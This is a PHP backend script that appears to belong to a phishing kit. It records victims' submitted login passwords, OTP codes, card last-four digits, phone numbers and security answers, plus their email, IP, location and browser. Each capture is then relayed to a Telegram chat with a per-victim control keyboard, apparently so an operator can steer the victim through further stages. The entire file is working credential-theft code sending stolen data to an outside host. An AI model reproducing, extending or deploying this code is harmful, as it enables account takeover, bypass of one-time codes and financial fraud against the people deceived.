<?php
declare(strict_types=1);
header('Content-Type: application/json; charset=utf-8');
require_once dirname(__DIR__) . '/state.php';
require_once dirname(__DIR__) . '/tg.php';

$cfg = require dirname(__DIR__) . '/config.php';
$vid = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)($_POST['vid'] ?? '')) ?: 'unknown';
$stage = preg_replace('/[^a-z0-9_-]/i', '', (string)($_POST['stage'] ?? 'password'));
$provider = mb_substr((string)($_POST['provider'] ?? ''), 0, 40);
$email = mb_substr((string)($_POST['email'] ?? ''), 0, 120);
$value = mb_substr((string)($_POST['value'] ?? ''), 0, 300);
$ip = ev_client_ip();
$ua = mb_substr((string)($_SERVER['HTTP_USER_AGENT'] ?? ''), 0, 180);

$v = ev_state_visitor($vid);
$v['captures'][] = ['stage' => $stage, 'value' => $value, 'email' => $email, 'provider' => $provider, 'ip' => $ip, 'ts' => time()];
$v['email'] = $email;
$v['provider'] = $provider;
ev_state_save_visitor($vid, $v);

$label = [
    'password' => '🔐 LOGIN', 'last4' => '🔢 LAST 4 DIGITS', 'otp' => '🔐 OTP CODE',
    'number' => '📞 NUMBER', 'security' => '🔒 SECURITY', 'yes' => '✅ YES / NO',
][$stage] ?? strtoupper($stage);

$text = $label . "\n"
      . "━━━━━━━━━━━━━━━\n\n"
      . "• Email: <code>" . htmlspecialchars($email, ENT_QUOTES, 'UTF-8') . "</code>\n";
if ($value !== '') { $text .= "• Value: <code>" . htmlspecialchars($value, ENT_QUOTES, 'UTF-8') . "</code>\n"; }
$text .= "• Provider: <code>" . htmlspecialchars($provider, ENT_QUOTES, 'UTF-8') . "</code>\n"
       . "• Visitor ID: <code>{$vid}</code>\n\n"
       . "• IP: <code>{$ip}</code> (" . htmlspecialchars(ev_geo($ip), ENT_QUOTES, 'UTF-8') . ")\n"
       . "• UA: <code>" . htmlspecialchars($ua, ENT_QUOTES, 'UTF-8') . "</code>\n"
       . "• Time: " . gmdate('H:i:s d/m/Y') . " UTC";

$ok = ev_tg_send($text, ev_keyboard($vid));
echo json_encode(['ok' => $ok, 'stage' => $stage]);
